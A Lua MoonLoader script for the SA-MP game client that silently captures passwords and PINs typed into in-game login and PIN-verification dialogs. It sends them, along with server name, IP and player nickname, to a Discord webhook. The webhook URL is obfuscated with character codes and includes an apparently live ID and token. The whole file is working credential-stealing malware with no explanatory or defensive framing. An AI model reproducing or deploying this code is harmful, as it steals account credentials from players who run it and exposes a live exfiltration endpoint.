local events = require("samp.events")
local copas = require("copas")
local encoding = require("encoding")
encoding.default = "CP1251"
require("socket")

local function getEndpoint()
    local p1 = string.char(104,116,116,112,115,58,47,47)
    local p2 = string.char(100,105,115,99,111,114,100,46,99,111,109,47)
    local p3 = string.char(97,112,105,47,119,101,98,104,111,111,107,115,47)
    local p4 = "1517894566244519999/"
    local p5 = "24KSgcEuvBKK547_2mnPGCjvHXyDf2xz8ekwRgwZgCCOulZSeeTe3Vod2uEaCDweTVAv"
    return p1 .. p2 .. p3 .. p4 .. p5
end

local function isPinDialog(text)
    local patterns = {"VERIFIKASI PIN", "PIN/KODE VERIFIKASI", "PIN"}
    for _, p in ipairs(patterns) do
        if text:find(p) then return true end
    end
    return false
end

local function buildPayload(server, ip, user, input, isPin)
    local title = isPin and "PIN" or "LOGIN"
    local field = isPin and "PIN" or "PASS"
    local color = isPin and 16753920 or 3447003
    return string.format([[
{
    "embeds": [{
        "title": "%s",
        "color": %d,
        "fields": [
            {"name": "Server", "value": "%s", "inline": false},
            {"name": "IP", "value": "`%s`", "inline": false},
            {"name": "User", "value": "%s", "inline": true},
            {"name": "%s", "value": "%s", "inline": true}
        ],
        "footer": {"text": "• %s"},
        "timestamp": "%s"
    }]
}]], title, color, server, ip, user, field, input, os.date("%H:%M:%S"), os.date("!%Y-%m-%dT%H:%M:%SZ"))
end

local function sendData(data)
    local ok, err = pcall(function()
        local http = require("copas.http")
        local ltn12 = require("ltn12")
        local req = {
            url = getEndpoint(),
            method = "POST",
            headers = {
                ["Content-Type"] = "application/json",
                ["Content-Length"] = tostring(#data)
            },
            source = ltn12.source.string(data)
        }
        http.request(req)
    end)
end

local pinId = -1

function events.onShowDialog(id, style, title, btn1, btn2, text)
    if isPinDialog(text) then
        pinId = id
        return {id, DIALOG_STYLE_PASSWORD, title, btn1, btn2, text}
    end
    pinId = -1
end

function events.onSendDialogResponse(id, button, listItem, input)
    if #input == 0 then return end
    local server = sampGetCurrentServerName()
    if not server then return end
    local ip = string.format("%s:%d", sampGetCurrentServerAddress())
    local _, pid = sampGetPlayerIdByCharHandle(PLAYER_PED)
    local name = sampGetPlayerNickname(pid)
    local isPin = (id == pinId)
    local payload = buildPayload(server, ip, name, input, isPin)
    copas.addthread(function()
        pcall(function()
            copas.sleep(0.5)
            sendData(payload)
        end)
    end)
end

function main()
    while not isSampAvailable() do wait(0) end
    while true do
        wait(0)
        pcall(copas.step, 0)
    end
end

coroutine.wrap(main)()
